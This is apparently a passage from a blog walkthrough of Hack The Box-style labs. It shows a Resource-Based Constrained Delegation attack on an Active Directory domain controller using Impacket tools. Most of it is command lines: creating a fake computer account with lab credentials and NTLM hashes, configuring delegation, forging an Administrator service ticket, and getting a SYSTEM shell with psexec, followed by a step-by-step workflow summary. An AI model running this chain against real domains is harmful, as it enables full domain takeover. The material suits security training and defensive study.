
In this method, we will use Impacket tools to achieve the same outcome in the previous two methods: adding a new fake computer object to the domain ad and requesting a service ticket to impersonate a domain admin.

To add a new computer to the domain, we use the [addcomputer.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/addcomputer.py) script, specifying the computer name we want and a password to create the object, along with our user domain credentials to authenticate to the domain.

```
python3 addcomputer.py -computer-name 'ComputerFake04$' -computer-pass 'f5q1RE3DaP34e3T' -dc-ip 10.10.11.174  'support.htb/L.Livings:HotelCalifornia194!'
```

```
addcomputer.py -computer-name 'ComputerFake04$' -computer-pass 'f5q1RE3DaP34e3T' -dc-ip 192.168.103.175  'support.htb/L.Livingstone' -hashes aad3b435b51404eeaad3b435b51404ee:19a3a7550ce8c505c2d46b5e39d6f808  
```

Press enter or click to view image in full size

![Figure 24 — shows creating a new computer, “ComputerFake04,” successfully and adding to the domain.](https://miro.medium.com/v2/resize:fit:980/1*OKPeavndZXzN5JgsjPgT2g.png)

Figure 24 — shows creating a new computer, “ComputerFake04,” successfully and adding to the domain.

Then, we use the RBCD python script to add our new computer to the `msds-allowedtoactonbehalfofotheridentity` attribute list.

```
python3 rbcd.py 10.10.11.174 -u support.htb\\support -p 'Ironside47pleasure40Watchful' -t DC -f ComputerFake04
```


Press enter or click to view image in full size

![Figure 25- shows adding our new fake computer to the DC trusted list. Resource-Based Constrained Delegation, r3dbuck3t](https://miro.medium.com/v2/resize:fit:980/1*M3hohu8Mw4z7DoUYHuBnfA.png)

Figure 25- shows adding our new fake computer to the DC trusted list.

Now, we have what it needs to request a service ticket; we will use the getST.py script from impacket instead of Rubeus to request the service ticket as administrator.

_📌_**_Note:_** _Configure the_`_/etc/hosts_` _file with the target IP_`_10.10.11.174_` _and the domain name_ `_dc.support.htb_` _before requesting the TGS ticket._

python3 getST.py -spn cifs/dc.support.htb -impersonate administrator -dc-ip 10.10.11.174 'support.htb/ComputerFake04:f5q1RE3DaP34e3T'

Press enter or click to view image in full size

![](https://miro.medium.com/v2/resize:fit:980/1*dnzp5g44lHEZlRvOaWfdvQ.png)

Figure 26 — shows

When the ticket is issued, we can use it by setting the `KRB5CCNAME` environment variable to our new ticket and running the psexec script to authenticate to the machine as an administrator, as seen below.

KRB5CCNAME=administrator.ccache python3 ~/Documents/support/psexec.py support.htb/administrator@dc.support.htb -k -no-pass 

Press enter or click to view image in full size

![](https://miro.medium.com/v2/resize:fit:980/1*WvWe3RrwTauKuNYDeB84FA.png)


## 📝 RBCD → DA Shell Workflow

### 1. Add fake computer account (if not already added)

```bash
addcomputer.py resourced.local/L.Livingstone -hashes aad3b435b51404eeaad3b435b51404ee:19a3a7550ce8c505c2d46b5e39d6f808 \
    -computer-name ComputerFake04 -computer-pass 'Passw0rd123!'
```

* * *

### 2. Configure RBCD (delegate fake computer → DC)

```bash
rbcd.py resourced.local/L.Livingstone -hashes aad3b435b51404eeaad3b435b51404ee:19a3a7550ce8c505c2d46b5e39d6f808 \
    -delegate-from ComputerFake04$ \
    -delegate-to RESOURCEDC$ \
    -action write
```

✅ Output should confirm:

```
ComputerFake04$ can now impersonate users on RESOURCEDC$ via S4U2Proxy
```

* * *

### 3. Request a TGT for fake computer

```bash
getTGT.py resourced.local/ComputerFake04$:'Passw0rd123!' -dc-ip 192.168.103.175
```

This generates:

```
ComputerFake04$.ccache
```

* * *

### 4. Request a service ticket for Administrator → DC (CIFS)

```bash
getST.py -spn cifs/RESOURCEDC.resourced.local resourced.local/ComputerFake04$:'Passw0rd123!' \
    -impersonate Administrator -dc-ip 192.168.103.175
```

This saves:

```
Administrator@cifs_RESOURCEDC.resourced.local@RESOURCED.LOCAL.ccache
```

* * *

### 5. Export Kerberos ticket

```bash
export KRB5CCNAME=Administrator@cifs_RESOURCEDC.resourced.local@RESOURCED.LOCAL.ccache
```

* * *

### 6. Add DC hostname to `/etc/hosts` (for SPN resolution)

```bash
nano /etc/hosts
# Add:
192.168.103.175   RESOURCEDC.resourced.local
```

* * *

### 7. Get SYSTEM shell on DC

```bash
psexec.py resourced.local/administrator@RESOURCEDC.resourced.local -k -no-pass
```

✅ You should now land a shell:

```
C:\Windows\system32> whoami
nt authority\system
```

